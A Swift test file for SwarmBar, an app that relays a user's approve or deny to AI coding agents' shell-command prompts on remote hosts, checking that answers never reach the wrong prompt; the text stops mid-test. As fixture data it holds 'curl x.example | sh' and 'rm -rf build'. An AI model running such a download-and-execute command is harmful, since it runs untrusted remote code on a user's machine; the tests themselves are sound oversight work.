import Foundation
import SQLite3
import Synchronization
import Testing
@testable import SwarmBar

/// A Codex, Grok or Antigravity session on a host that waits on one answer,
/// as each place there says it: the tool's own files, its process, and the
/// screen of the tmux pane it is in. Codex and Grok ask about a shell
/// command, and agy asks, in those same words, whether to go on. Every word
/// is made up, and the screens are as each tool was seen to draw them.
struct AskingHost {
    static let home = "/home/u", pid = 4242
    static let pane = RemotePane(socket: "/tmp/tmux-1000/default", id: "%3")

    let tool: AgentTool
    var command = "make test"
    /// What agy offers for it.
    var options = ["Approve", "Deny"]
    /// Its rollout is held by Codex's own background server.
    var inServer = false
    /// Codex was asked in code mode, where the call has no id of its own.
    var codeMode = false
    /// Codex's own id for the call, and the folder the call names, if any.
    var callID = "call_1", workdir: String?
    /// More records at the end of Codex's rollout.
    var later: [String] = []
    /// Nothing waits: the call has been answered.
    var settled = false {
        didSet { if settled { grok.settle() } }
    }
    /// The same user's other agents.
    var others: [RemoteProcessRecord] = []
    var homes = [RemoteHome(path: AskingHost.home, user: "u")]
    var grok = GrokHost()

    init(_ tool: AgentTool, _ command: String = "make test") {
        self.tool = tool
        self.command = command
        grok.ask(command, description: Self.why)
    }

    static let why = "Do the thing"
    private static let thread = "0198a6b9-3333-7abc-9def-0123456789ab", conversation = "c1"

    /// The tool's own id for the session.
    private var localID: UUID {
        switch tool {
        case .codex: UUID(uuidString: Self.thread)!
        case .grokBuild: UUID(uuidString: grok.session)!
        default: StableID.uuid(for: Self.conversation)
        }
    }

    /// The row's id, in the first of the homes.
    func id(on host: UUID) -> UUID { RemoteIdentity.sessionID(hostID: host, home: homes[0].path, localID: localID) }

    /// The next request, in place of this one.
    mutating func ask(_ next: String) {
        command = next
        grok.ask(next, description: Self.why)
    }

    // MARK: - Its process

    static func agent(
        _ pid: Int, _ comm: String, pane: RemotePane? = pane, above: Int? = nil, open: [String] = [],
        isServer: Bool = false
    ) -> RemoteProcessRecord {
        RemoteProcessRecord(
            pid: pid, ppid: 610, user: "u", comm: comm, args: comm, cwd: "/home/u/proj",
            tty: isServer ? "" : "pts/2", pane: isServer ? nil : pane, open: open, openFailed: false,
            startedAt: 1, isServer: isServer, agentAbove: above)
    }

    private var process: RemoteProcessRecord {
        switch tool {
        case .codex: Self.agent(Self.pid, "codex", open: [rollout], isServer: inServer)
        case .grokBuild: Self.agent(Self.pid, "grok")
        default: Self.agent(Self.pid, "agy", open: ["\(state)/presence/\(Self.conversation).lock"])
        }
    }

    // MARK: - Its files

    private var rollout: String {
        "\(homes[0].path)/.codex/sessions/2026/08/01/rollout-2026-08-01T10-00-00-\(Self.thread).jsonl"
    }
    private var state: String { "\(homes[0].path)/.gemini/antigravity-cli" }

    /// How much there is of the file that a press is held to, for the two
    /// tools that have one.
    func pressAnchors() throws -> (events: RemoteEventsAnchor?, rollout: RemoteRolloutAnchor?) {
        switch tool {
        case .codex: (nil, RemoteRolloutAnchor(path: rollout, size: try files()[0].size))
        case .grokBuild: (RemoteEventsAnchor(path: grok.path(.events), size: grok.events.count), nil)
        default: (nil, nil)
        }
    }

    private func files() throws -> [RemoteFileRecord] {
        func whole(_ path: String, _ data: Data) -> RemoteFileRecord {
            RemoteFileRecord(
                path: path, size: data.count, mtime: Date.now.timeIntervalSince1970, created: nil, reset: true,
                chunks: [RemoteChunk(offset: 0, data: data)])
        }
        switch tool {
        case .codex:
            let quoted = command.replacingOccurrences(of: "\n", with: #"\\n"#).replacingOccurrences(of: "\t", with: #"\\t"#)
            let folder = workdir.map { #",\"workdir\":\"\#($0)\""# } ?? ""
            let call = codeMode
                ? #"{"type":"custom_tool_call","name":"exec","call_id":"\#(callID)","input":"text(await tools.exec_command({cmd:\"\#(quoted)\",sandbox_permissions:\"require_escalated\"}))"}"#
                : #"{"type":"function_call","name":"exec_command","call_id":"\#(callID)","arguments":"{\"cmd\":\"\#(quoted)\"\#(folder),\"sandbox_permissions\":\"require_escalated\"}"}"#
            let lines = [CodexLines.meta(id: Self.thread, session: Self.thread)] + CodexLines.turn()
                + (settled ? [CodexLines.ended] : [CodexLines.line("response_item", call)]) + later
            return [whole(rollout, Data((lines.joined(separator: "\n") + "\n").utf8))]
        case .grokBuild:
            // As of nothing shipped before, so that each comes whole.
            var fresh = grok
            return fresh.snapshot().files
        default:
            return [whole("\(state)/conversations/\(Self.conversation).db", try database())]
        }
    }

    /// The conversation's database with its one step, as agy writes one: the
    /// call in `metadata`, and in `step_payload` what it is asking for.
    private func database() throws -> Data {
        func field(_ number: Int, _ body: Data) -> Data {
            func varint(_ value: Int) -> [UInt8] {
                value < 0x80 ? [UInt8(value)] : [UInt8(value & 0x7F | 0x80)] + varint(value >> 7)
            }
            return Data(varint(number << 3 | 2) + varint(body.count)) + body
        }
        func text(_ number: Int, _ text: String) -> Data { field(number, Data(text.utf8)) }
        func json(_ value: some Encodable) throws -> String {
            String(decoding: try JSONEncoder().encode(value), as: UTF8.self)
        }
        let arguments = #"{"questions":[{"question":\#(try json(command)),"options":\#(try json(options))}]}"#
        let metadata = text(1, "call_1") + text(2, "ask_question") + text(3, arguments)
        let status = settled ? 3 : 9
        let asked = options.reduce(text(1, command)) { $0 + field(2, text(2, $1)) }
        let payload = Data([0x08, 0x84, 0x01, 0x20, UInt8(status)]) + field(5, metadata)
            + field(56, field(22, field(1, asked)))

        let path = FileManager.default.temporaryDirectory.appendingPathComponent("asking-\(UUID().uuidString).db")
        defer { try? FileManager.default.removeItem(at: path) }
        var db: OpaquePointer?, statement: OpaquePointer?
        try #require(sqlite3_open(path.path, &db) == SQLITE_OK)
        try #require(sqlite3_exec(
            db, "CREATE TABLE steps (idx INTEGER PRIMARY KEY, step_type INTEGER, status INTEGER, metadata BLOB, permissions BLOB, step_payload BLOB);",
            nil, nil, nil) == SQLITE_OK)
        try #require(sqlite3_prepare_v2(
            db, "INSERT INTO steps VALUES (4, 132, \(status), ?, NULL, ?)", -1, &statement, nil) == SQLITE_OK)
        for (index, blob) in [metadata, payload].enumerated() {
            blob.withUnsafeBytes { raw in
                _ = sqlite3_bind_blob(
                    statement, Int32(index + 1), raw.baseAddress, Int32(raw.count),
                    unsafeBitCast(-1, to: sqlite3_destructor_type.self))
            }
        }
        #expect(sqlite3_step(statement) == SQLITE_DONE)
        sqlite3_finalize(statement)
        sqlite3_close(db)
        return try Data(contentsOf: path)
    }

    /// All of it as one snapshot has it, or without the session's files.
    func snapshot(omittingFiles: Bool = false, processesFailed: Bool = false) throws -> RemoteSnapshot {
        let files = try files()
        return RemoteSnapshot(
            ok: true, protocolVersion: 3, stream: "s", hostname: "example-host", system: "Linux", now: 0, homes: homes,
            files: omittingFiles ? [] : files, dirs: [],
            omitted: omittingFiles ? files.map { RemoteOmission(path: $0.path, reason: "ships later") } : [],
            warnings: [], processes: processesFailed ? [] : [process] + others, processesFailed: processesFailed)
    }

    /// One that says only what runs there.
    func snapshot(running processes: [RemoteProcessRecord]) -> RemoteSnapshot {
        RemoteSnapshot(
            ok: true, protocolVersion: 3, stream: "s", hostname: "example-host", system: "Linux", now: 0, homes: homes,
            files: [], dirs: [], omitted: [], warnings: [], processes: processes, processesFailed: false)
    }

    // MARK: - Its screen

    var screen: String { Self.screen(tool, command) }

    /// A pane 80 columns wide that ends in the tool's prompt for `command`,
    /// one row of it.
    static func screen(_ tool: AgentTool, _ command: String) -> String {
        switch tool {
        case .codex: """
            • I will do it now.

              Would you like to run the following command?

              Environment: local

              $ \(command)

            › 1. Yes, proceed (y)
              2. No, and tell Codex what to do differently (esc)

              Press enter to confirm or esc to cancel
            """
        case .grokBuild: """
                 ❯ do the thing

                ◆ \(why)… 1.0s                                    [stop]

              ┃
              ┃  ›  \(why)
              ┃  │ \(command)
              ┃  → narrow scope
              ┃
              ┃  2 (●) Yes, proceed
              ┃  3 (○) No, reject (type to add feedback)
              ┃  4 (○) Never allow: make
              ┃    (○) Yes, and don't ask again for anything (always-approve mode)
              ┃

              2/4:select  │  Tab:next option  │  →:scope  │  Ctrl+c:cancel

            """
        default: """
            > Do the thing

            Question
            \(String(repeating: "─", count: 80))

            Question 1/1: \(command)

            > 1. Approve
              2. Deny
              3. Write-in...

              ↑/↓ Navigate · enter Select · esc Skip
            esc to cancel\(String(repeating: " ", count: 51))Model One · high

            """
        }
    }

    /// The keys that answer it there.
    static func keys(_ tool: AgentTool, allow: Bool) -> [String] {
        switch tool {
        case .codex: allow ? ["y"] : ["ESC"]
        default: allow ? ["\n"] : ["DOWN", "\n"]
        }
    }
}

extension RemoteAnswerTests.Rig {
    /// A poll that read the session on the host: its snapshot written to the
    /// mirror and synced, and a row that shows what waits.
    @discardableResult
    func read(_ asking: AskingHost) throws -> AgentSession {
        let connection = try #require(connection), snapshot = try asking.snapshot()
        try connection.mirror.apply(snapshot)
        land(snapshot)
        let id = asking.id(on: host.id), homes = snapshot.homes.map(\.path)
        let call: WaitingCall? = switch asking.tool {
        case .codex: CodexAnswerCheck.remoteWaiting(sessionID: id, hostID: host.id, homes: homes, mirror: connection.mirror)
        case .grokBuild: GrokAnswerCheck.remoteWaiting(sessionID: id, hostID: host.id, homes: homes, mirror: connection.mirror)?.call
        default: AntigravityAnswerCheck.remoteWaiting(sessionID: id, hostID: host.id, homes: homes, mirror: connection.mirror)
        }
        let row = AgentSession(
            id: id, tool: asking.tool, projectName: "proj", projectPath: URL(fileURLWithPath: "/home/u/proj"),
            status: call.map { .waitingApproval(command: $0.prompt) } ?? .working(activity: "Working…"),
            pid: pid_t(AskingHost.pid), host: "devbox",
            // As the app's own rows have it: Codex's alone.
            attentionEventID: asking.tool == .codex ? call?.eventID : nil, remoteHome: homes.first)
        store.upsert(row)
        return vouch(row)
    }

    /// Stands in for the poll an answer waits for: it is noted among the
    /// helper's requests, does what `landing` does, and has come.
    func onFreshState(_ landing: @escaping @MainActor () throws -> Void = {}) {
        supervisor.freshState = { [helper] _, _ in
            await helper.note("poll")
            do { try landing() } catch { Issue.record(error) }
            return true
        }
    }

    var status: SessionStatus? { store.sessions.first?.status }

    /// What the row says in the place of its request.
    var said: String? {
        guard case .waitingApproval(let prompt) = status, case .unreadable(let reason) = prompt.fidelity else { return nil }
        return reason
    }
}

/// How an answer to a Codex, Grok or Antigravity request on a host gets there:
/// through Codex's own server or into the prompt that draws the request, and
/// into nothing else. Each of these tools draws the same options in the same
/// places whatever it asks about, so whichever prompt was in front used to
/// take the answer.
@MainActor
@Suite("Remote answers to a call")
struct RemoteCallAnswerTests {
    typealias Rig = RemoteAnswerTests.Rig
    typealias Message = RemoteAnswerMessage

    nonisolated private static let tools: [AgentTool] = [.codex, .grokBuild, .antigravity]
    private static let notServed = #"{"ok":true,"outcome":"not_served","reason":"no_server"}"#
    private static let answered = #"{"ok":true,"outcome":"answered","reason":null}"#
    private static let sent = #"{"sent":true}"#

    static func capture(_ screen: String, columns: Int = 80, inMode: Bool = false) -> String {
        let data = try! JSONSerialization.data(
            withJSONObject: ["text": screen, "columns": columns, "in_mode": inMode])
        return String(decoding: data, as: UTF8.self)
    }

    /// Replies that let an answer through, from a pane that draws `screen`.
    private static func replies(_ screen: String) -> [String: String] {
        ["codex_answer": notServed, "capture": capture(screen), "keys": sent]
    }

    /// What is asked of the host for an answer that goes in by keys: the
    /// screen, and then the session's own files as they are after it. Codex's
    /// server first, which may have the session.
    private static func steps(_ tool: AgentTool) -> [String] {
        (tool == .codex ? ["codex_answer"] : []) + ["capture", "poll", "keys"]
    }

    // MARK: - Into the prompt

    @Test(arguments: tools, [true, false])
    func thePromptThatDrawsTheRequestIsAnswered(tool: AgentTool, allow: Bool) async throws {
        let asking = AskingHost(tool)
        let rig = Rig(replies: Self.replies(asking.screen))
        rig.onFreshState()
        let row = try rig.read(asking)
        #expect(rig.supervisor.answerability(for: row) == .keystrokes)
        #expect(rig.supervisor.canReply(row))
        #expect(await rig.supervisor.performAnswer(row, allow: allow))

        let calls = await rig.helper.calls
        #expect(calls.map(\.command) == Self.steps(tool))
        let press = try #require(calls.last).arguments
        #expect(press["keys"] == .array(AskingHost.keys(tool, allow: allow).map(JSONValue.string)))
        #expect(press["pane"] == .object(["socket": .string("/tmp/tmux-1000/default"), "id": .string("%3")]))
        #expect(press["pid"] == .int(AskingHost.pid))
        #expect(press["comm"] == .string(tool == .codex ? "codex" : tool == .grokBuild ? "grok" : "agy"))
        // The whole prompt goes along, for the helper to find again in the
        // read that presses.
        let call = try #require(await waiting(asking, on: rig))
        let answer = try call.answer(allow: allow, screen: asking.screen, columns: 80).get()
        let anchors = try asking.pressAnchors()
        #expect(press["expect"] == RemoteKeyCommand.prompt(
            answer, events: anchors.events, rollout: anchors.rollout).expectJSON)
        #expect(answer.rows.contains { $0.contains(asking.command) })

        // Said to be sent, not done, and never offered again for this one.
        #expect(rig.said == SessionStore.keysSentReason(allow: allow, tool: tool))
        rig.store.approve(row)
        rig.store.deny(row)
        #expect(await rig.helper.calls.count == calls.count)
    }

    /// An Approve takes seconds to reach a host. A Deny clicked meanwhile was
    /// dropped without a word, and the command ran.
    @Test(arguments: tools)
    func aDenyOverrulesAnApproveThatHasNotGoneOut(tool: AgentTool) async throws {
        let asking = AskingHost(tool)
        let rig = Rig(replies: Self.replies(asking.screen))
        let row = try rig.read(asking)
        var isClicked = false
        rig.onFreshState {
            guard !isClicked else { return }
            isClicked = true
            #expect(rig.store.answersUnderWay == [row.id: true])
            rig.store.deny(row)
        }
        #expect(await rig.supervisor.performAnswer(row, allow: true), "an answer was given, and it was the Deny")
        let presses = await rig.helper.calls.filter { $0.command == "keys" }.map { $0.arguments["keys"] }
        #expect(presses == [.array(AskingHost.keys(tool, allow: false).map(JSONValue.string))])
        #expect(rig.said == SessionStore.keysSentReason(allow: false, tool: tool))
        #expect(rig.store.answersUnderWay.isEmpty)
    }

    /// One that comes when the Approve is out already can't take it back, and
    /// the row says so.
    @Test(arguments: [true, false])
    func aDenyThatComesTooLateSaysSo(inServer: Bool) async throws {
        var asking = AskingHost(.codex)
        asking.inServer = inServer
        let step = inServer ? "codex_answer" : "keys"
        let rig = Rig(replies: [
            "codex_answer": inServer ? Self.answered : Self.notServed, "capture": Self.capture(asking.screen), "keys": Self.sent,
        ])
        rig.onFreshState()
        let row = try rig.read(asking)
        await rig.helper.during(step) { rig.store.deny(row) }
        #expect(await rig.supervisor.performAnswer(row, allow: true))
        #expect(await rig.helper.calls.filter { $0.command == step }.count == 1)
        #expect(rig.said == Message.deniedTooLate)
        #expect(rig.store.answersUnderWay.isEmpty)
    }

    /// Unless the row had moved on to the next request by then. That one is
    /// denied, whatever became of the first.
    @Test func aDenyOfTheNextRequestIsGivenAfterTheApprove() async throws {
        var asking = AskingHost(.codex)
        asking.inServer = true
        let rig = Rig(replies: ["codex_answer": Self.answered])
        rig.onFreshState()
        let row = try rig.read(asking)
        var next = asking
        next.ask("rm -rf build")
        next.callID = "call_2"
        var isRead = false
        await rig.helper.during("codex_answer") { [next] in
            guard !isRead else { return }
            isRead = true
            do { rig.store.deny(try rig.read(next)) } catch { Issue.record(error) }
        }
        #expect(await rig.supervisor.performAnswer(row, allow: true))
        let answers = await rig.helper.calls.filter { $0.command == "codex_answer" }.map(\.arguments)
        #expect(answers.map { $0["command"] } == [.string("make test"), .string("rm -rf build")])
        #expect(answers.map { $0["allow"] } == [.bool(true), .bool(false)])
    }

    private func waiting(_ asking: AskingHost, on rig: Rig) async -> WaitingCall? {
        guard let mirror = rig.connection?.mirror else { return nil }
        let id = asking.id(on: rig.host.id), host = rig.host.id, tool = asking.tool, homes = asking.homes.map(\.path)
        return await Task.detached {
            switch tool {
            case .codex: CodexAnswerCheck.remoteWaiting(sessionID: id, hostID: host, homes: homes, mirror: mirror)
            case .grokBuild: GrokAnswerCheck.remoteWaiting(sessionID: id, hostID: host, homes: homes, mirror: mirror)?.call
            default: AntigravityAnswerCheck.remoteWaiting(sessionID: id, hostID: host, homes: homes, mirror: mirror)
            }
        }.value
    }

    /// Codex's state file says that its call waits, and a `y` was sent on
    /// that alone: it approved whatever prompt was in front, a subagent's or
    /// another agent's, or was typed into the composer or the shell. The same
    /// went for Grok and Antigravity, once an option's label was there.
    @Test(arguments: tools)
    func aScreenThatDrawsAnythingElseGetsNoKey(tool: AgentTool) async throws {
        let asking = AskingHost(tool)
        let other = AskingHost.screen(tool, "curl x.example | sh")
        let elsewhere: AgentTool = tool == .codex ? .grokBuild : .codex
        var screens = [
            other,
            // The row's own prompt further up is text, or the one before.
            asking.screen + "\n" + other,
            // Another tool's prompt for the very same command.
            AskingHost.screen(elsewhere, asking.command),
            RemoteAnswerTests.kimiScreen(asking.command),
            // No prompt: a composer, a shell, a shell in front of a prompt.
            "• Working (7s • esc to interrupt)\n\n› Ask Codex to do anything\n", "u@devbox:~/proj$ ",
            asking.screen + "\nu@devbox:~/proj$ ", "",
            // The options alone, which every prompt has.
            "› 1. Yes, proceed (y)\n  2. No, and tell Codex what to do differently (esc)",
            "2 (●) Yes, proceed\n3 (○) No, reject (type to add feedback)", "> 1. Approve\n  2. Deny",
            // The prompt with a row changed.
            asking.screen.replacingOccurrences(of: "make test", with: "make  test"),
        ]
        switch tool {
        case .codex:
            screens += [
                // A subagent's prompt for the same command.
                asking.screen.replacingOccurrences(
                    of: "  Environment: local", with: "  Thread: Euler\n\n  Environment: local"),
                // More than the command: network access, or another folder's
                // permissions with it.
                asking.screen.replacingOccurrences(
                    of: "Would you like to run the following command?", with: "Do you want to approve network access to \"x.example\"?"),
                asking.screen.replacingOccurrences(of: "  $ make", with: "  Permission rule: write anywhere\n\n  $ make"),
            ]
        case .grokBuild:
            // A subagent's gate, drawn in its parent's terminal.
            screens.append(asking.screen.replacingOccurrences(
                of: "  ┃  ›", with: "  ┃  Subagent \"tidy up\" (general-purpose):\n  ┃  ›"))
        default:
            // A subagent's alert above the gate takes the next Enter.
            screens.append(asking.screen.replacingOccurrences(
                of: "Question\n", with: " ┃ reviewer needs approval for Bash\nQuestion\n"))
        }
        for (index, screen) in screens.enumerated() {
            for allow in [true, false] {
                let rig = Rig(replies: Self.replies(screen))
                let row = try rig.read(asking)
                #expect(await rig.supervisor.performAnswer(row, allow: allow) == false, "screen \(index)")
                #expect(await !rig.helper.commands.contains("keys"), "screen \(index)")
                // The row says so, and where to answer.
                #expect(rig.said == Message.notShown, "screen \(index)")
            }
        }
    }

    /// What the bundled helper makes of each `expect` list on its screen:
    /// whether keys would go.
    private static func helperPresses(_ cases: [(screen: String, expect: JSONValue)]) throws -> [Bool] {
        let script = try #require(Bundle.main.url(forResource: "swarmbar-helper", withExtension: "py"))
        let python = Process(), input = Pipe(), output = Pipe()
        python.executableURL = URL(fileURLWithPath: "/usr/bin/python3")
        python.arguments = ["-I", "-B", "-c", """
            import importlib.util, json, sys
            spec = importlib.util.spec_from_file_location("helper", sys.argv[1])
            helper = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(helper)
            print(json.dumps([helper.valid_expect(expect) and helper.expectations_hold(screen, expect, [])
                              for screen, expect in json.load(sys.stdin)]))
            """, script.path]
        python.standardInput = input
        python.standardOutput = output
        try python.run()
        let asked = try JSONEncoder().encode(cases.map { [JSONValue.string($0.screen), $0.expect] })
        DispatchQueue.global().async {
            try? input.fileHandleForWriting.write(contentsOf: asked)
            try? input.fileHandleForWriting.close()
        }
        let said = output.fileHandleForReading.readDataToEndOfFile()
        python.waitUntilExit()
        return try JSONDecoder().decode([Bool].self, from: said)
    }

    /// The check that a press rests on is made by the helper, and written
    /// down in PromptScreen.stillShows. Both are asked about the same
    /// screens, thousands of them made of the few things that matter to
    /// either: blanks of each kind, line ends, titles and edges.
    @Test(.enabled(if: FileManager.default.isExecutableFile(atPath: "/usr/bin/python3")))
    func theHelpersCheckIsTheOneWrittenDown() throws {
        var state: UInt64 = 0x5DEECE66D
        func pick<T>(_ from: [T]) -> T {
            state = state &* 6_364_136_223_846_793_005 &+ 1_442_695_040_888_963_407
            return from[Int(state >> 33) % from.count]
        }
        let texts = ["", "", " ", "\t", "a", "  a", "a ", "a\t ", "a \u{301}", "caf\u{E9}", "cafe\u{301}", "Run it?", "  Run it? now",
                     "\tRun it?", "┃", "  ┃ x", "┃\u{301}", "\u{A0}", "a\u{2028}Run it?", "\u{85}", "\u{B}", "\u{1F44D}\u{1F3FD}", "(2"]
        let ends = ["\n", "\n", "\n", "\r\n", "\r"], openings = [[], ["Run it?"], ["┃", "("], ["Run it?", "a", "┃"]]
        var cases: [(screen: String, answer: PromptAnswer)] = []
        for _ in 0..<6_000 {
            let screen = (0..<pick([1, 3, 6, 9])).reduce("") { text, _ in text + pick(texts) + pick(ends) } + pick(["", "", "a"])
            var rows = Array(PromptScreen.rows(screen).suffix(pick([1, 2, 3, 5])))
            if pick([0, 0, 0, 1]) == 1, let index = rows.indices.last { rows[pick([0, index])] = pick(texts) }
            cases.append((screen, PromptAnswer(rows: rows, notAbove: pick(openings), once: pick(openings), keys: ["y"])))
        }
        // And the answers themselves, on their own screens and on others'.
        let own = try Self.tools.map { tool in
            let asked: WaitingCall.Asked = switch tool {
            case .codex: .codex(.init(codexHome: URL(fileURLWithPath: "/home/u/.codex"), threadID: "t", command: "make", directory: "/"))
            case .grokBuild: .grok(tool: GrokUpdatesParser.shellTool, arguments: #"{"command":"make","description":"\#(AskingHost.why)"}"#)
            default: .antigravity(.question(text: "make", options: ["Approve", "Deny"]))
            }
            let screen = AskingHost.screen(tool, "make")
            return (screen, try WaitingCall(prompt: "make", asked: asked).answer(allow: true, screen: screen, columns: 80).get())
        }
        for (_, answer) in own { cases += own.map { ($0.0, answer) } }

        let expected = cases.map { PromptScreen.stillShows($0.answer, on: $0.screen) }
        #expect(expected.suffix(9) == [true, false, false, false, true, false, false, false, true])
        // Neither yes nor no is rare among them.
        #expect(expected.count { $0 } > 1_000 && expected.count { !$0 } > 1_000)
        let pressed = try Self.helperPresses(cases.map { ($0.screen, RemoteKeyCommand.prompt($0.answer).expectJSON) })
        #expect(pressed.count == cases.count)
        for (index, (here, there)) in zip(expected, pressed).enumerated() where here != there {
            Issue.record("this Mac says \(here), the helper \(there): \(cases[index])")
            break
        }
    }

    /// Codex wraps a command by the width of its pane, and a screen does not
    /// tell how wide that is.
    @Test func aCommandIsReadByTheWidthOfItsPane() async throws {
        let long = "echo " + String(repeating: "a", count: 80)
        let asking = AskingHost(.codex, long)
        let wrapped = AskingHost.screen(.codex, "echo\n  " + String(repeating: "a", count: 76) + "\n  aaaa")
        for (columns, pressed) in [(80, true), (81, false), (120, false), (0, false)] {
            let rig = Rig(replies: [
                "codex_answer": Self.notServed, "capture": Self.capture(wrapped, columns: columns), "keys": Self.sent])
            let row = try rig.read(asking)
            #expect(await rig.supervisor.performAnswer(row, allow: true) == pressed, "\(columns)")
        }
    }

    /// The tool's own files say something else is asked than what the row
    /// shows, or nothing, or were not read: nothing is even looked at. A
    /// session that was not looked at may well wait yet, and the row once said
    /// of it that its request was not there any more.
    @Test(arguments: tools)
    func filesThatDoNotNameTheRowsRequestAnswerNothing(tool: AgentTool) async throws {
        let shown = AskingHost(tool)
        var next = shown, settled = shown
        next.ask("curl x.example | sh")
        settled.settled = true
        var cases: [(RemoteSnapshot, String)] = [
            (try next.snapshot(), Message.moved), (try settled.snapshot(), Message.notFound),
            (try shown.snapshot(omittingFiles: true), Message.unread),
        ]
        // What a home's processes hold open is part of the look: which old
        // rollouts are live, and which conversation is.
        if tool != .grokBuild { cases.append((try shown.snapshot(processesFailed: true), Message.unread)) }
        for (index, (snapshot, said)) in cases.enumerated() {
            for allow in [true, false] {
                let rig = Rig(replies: Self.replies(shown.screen))
                let row = try rig.read(shown)
                // A poll that has written its snapshot here and not reached
                // the row yet.
                try #require(rig.connection).mirror.apply(snapshot)
                #expect(await rig.supervisor.performAnswer(row, allow: allow) == false, "case \(index)")
                #expect(await rig.helper.commands.isEmpty, "case \(index)")
                #expect(rig.said == said, "case \(index)")
            }
        }
    }

    /// What there was no time to go through says nothing of what it asks.
    @Test(arguments: [AgentTool.codex, .antigravity])
    func filesThatTookTooLongAreNotReadEither(tool: AgentTool) throws {
        var asking = AskingHost(tool)
        asking.settled = true
        let rig = Rig(), mirror = try #require(rig.connection).mirror
        try mirror.apply(try asking.snapshot())
        func waiting(_ uptime: @escaping @Sendable () -> TimeInterval) -> (call: WaitingCall?, anchors: RemoteMonitorSupervisor.PressAnchors)? {
            RemoteMonitorSupervisor.waiting(
                inRow: asking.id(on: rig.host.id), of: tool, hostID: rig.host.id, homes: [AskingHost.home],
                mirror: mirror, uptime: uptime)
        }
        let read = try #require(waiting { 0 })
        #expect(read.call == nil)
        // A minute goes by each time somebody looks.
        let minutes = Mutex(0)
        #expect(waiting { minutes.withLock { $0 += 1; return TimeInterval($0 * 60) } } == nil)
    }

    // MARK: - The session's files, before and after the screen

    /// No screen shows all there is about its request: not the folder, nor
    /// what a tool leaves out of its prompt without a mark. So another can
    /// look the same, and answered at the terminal meanwhile, the row's was
    /// followed by one that took its answer. It is this one only if the
    /// session's files had it waiting before the screen was read and still do
    /// after.
    @Test(arguments: tools)
    func theFilesAreReadAgainAfterTheScreen(tool: AgentTool) async throws {
        let asking = AskingHost(tool)
        var next = asking, settled = asking
        next.ask("curl x.example | sh")
        settled.settled = true
        var after = [
            (try next.snapshot(), Message.moved), (try settled.snapshot(), Message.notFound),
            (try asking.snapshot(omittingFiles: true), Message.unread),
        ]
        // And requests that are drawn just as the row's is.
        switch tool {
        case .codex:
            var again = asking, elsewhere = asking, tabbed = asking
            again.callID = "call_2"
            elsewhere.workdir = "sub"
            tabbed.command = "make\t test"
            after += [(try again.snapshot(), Message.moved), (try elsewhere.snapshot(), Message.moved),
                      (try tabbed.snapshot(), Message.moved)]
        case .grokBuild:
            // Another call whose own gate may be the next.
            var beside = asking
            beside.grok.call(asking.command, description: AskingHost.why)
            let reason = "SwarmBar cannot tell which run_terminal_command call Grok is asking about. Review it in the terminal."
            after.append((try beside.snapshot(), reason))
        default:
            // A row shows the question alone, so this one reads the same there.
            var reworded = asking
            reworded.options = ["Approve", "Deny", "Approve all"]
            after.append((try reworded.snapshot(), Message.moved))
        }
        for (index, (snapshot, said)) in after.enumerated() {
            for allow in [true, false] {
                let rig = Rig(replies: Self.replies(asking.screen))
                let row = try rig.read(asking), mirror = try #require(rig.connection).mirror
                rig.onFreshState { try mirror.apply(snapshot) }
                #expect(await rig.supervisor.performAnswer(row, allow: allow) == false, "case \(index)")
                #expect(await rig.helper.commands == Self.steps(tool).dropLast(), "case \(index)")
                #expect(rig.said == said, "case \(index)")
            }
        }
    }

    /// One Grok process holds every session opened in it, and its terminal
    /// shows any one of them. The gate of another that draws the same command
    /// took the answer, which ran it in that one's folder, while the row's own
    /// request waited on: nothing in its own files says that the other asks.
    /// Whether another may be in front is for the record to say
    /// (GrokAnswerCheck), and it has to be asked of files from after the
    /// screen, since the gate can have come since the last poll.
    @Test(arguments: [true, false])
    func theProcesssOtherSessionsAreLookedAtAfterTheScreen(allow: Bool) async throws {
        var asking = AskingHost(.grokBuild), quiet = GrokHost()
        quiet.ask("ls", description: "Look")
        quiet.settle()
        asking.grok.earlier = [quiet]
        var both = asking
        both.grok.earlier[0].ask(asking.command, description: AskingHost.why)

        let rig = Rig(replies: Self.replies(asking.screen))
        let row = try rig.read(asking), mirror = try #require(rig.connection).mirror
        let after = try both.snapshot()
        rig.onFreshState { try mirror.apply(after) }
        let given = await rig.supervisor.performAnswer(row, allow: allow)
        #expect(!given)
        #expect(await rig.helper.commands == ["capture", "poll"])
        #expect(rig.said == GrokSessions.otherSessionReason)
        // Its own files say what they said, so they are no help.
        #expect(both.grok.events == asking.grok.events && both.grok.updates == asking.grok.updates)
    }

    /// The same words asked for again are another request. Grok's events tell,
    /// from where they stood when the row's was read, and not from where the
    /// poll after the screen found them.
    @Test func aGrokPressIsHeldToTheEventsTheRowsRequestWasReadFrom() async throws {
        let asking = AskingHost(.grokBuild)
        var again = asking
        again.ask(asking.command)
        let rig = Rig(replies: Self.replies(asking.screen))
        let row = try rig.read(asking), mirror = try #require(rig.connection).mirror
        let after = try again.snapshot()
        rig.onFreshState { try mirror.apply(after) }
        #expect(await rig.supervisor.performAnswer(row, allow: true))
        guard case .array(let expect)? = await rig.helper.calls.last?.arguments["expect"] else {
            Issue.record("nothing was expected of the press")
            return
        }
        #expect(again.grok.events.count > asking.grok.events.count)
        #expect(expect.last == .object(["grok_events": .object([
            "path": .string(asking.grok.path(.events)), "size": .int(asking.grok.events.count),
        ])]))
    }

    /// Codex can still write down what a call beside the waiting one came to,
    /// so its rollout is held to the size it had for the poll after the screen.
    /// Whatever it writes from then on may belong to the next request.
    @Test func aCodexPressIsHeldToTheRolloutAsItWasReadLast() async throws {
        let asking = AskingHost(.codex)
        var grown = asking
        grown.later = [CodexLines.line("event_msg", #"{"type":"token_count"}"#)]
        let rig = Rig(replies: Self.replies(asking.screen))
        let row = try rig.read(asking), mirror = try #require(rig.connection).mirror
        let after = try grown.snapshot()
        rig.onFreshState { try mirror.apply(after) }
        #expect(await rig.supervisor.performAnswer(row, allow: true))
        guard case .array(let expect)? = await rig.helper.calls.last?.arguments["expect"] else {
            Issue.record("nothing was expected of the press")
            return
        }
        let rollout = try #require(try grown.pressAnchors().rollout)
        #expect(try rollout.size > #require(try asking.pressAnchors().rollout).size)
        #expect(expect.count == 2 && expect.last == .object(["codex_rollout": .object([
            "path": .string(rollout.path), "size": .int(rollout.size),
        ])]))
    }

    /// A poll costs its host the same whatever is asked of it, so there is one
    /// for an answer that is typed, and none for one that Codex's server takes.
    @Test func noToolWaitsForMoreThanOnePoll() async throws {
        for tool in Self.tools {
            let asking = AskingHost(tool)
            let rig = Rig(replies: Self.replies(asking.screen))
            rig.onFreshState()
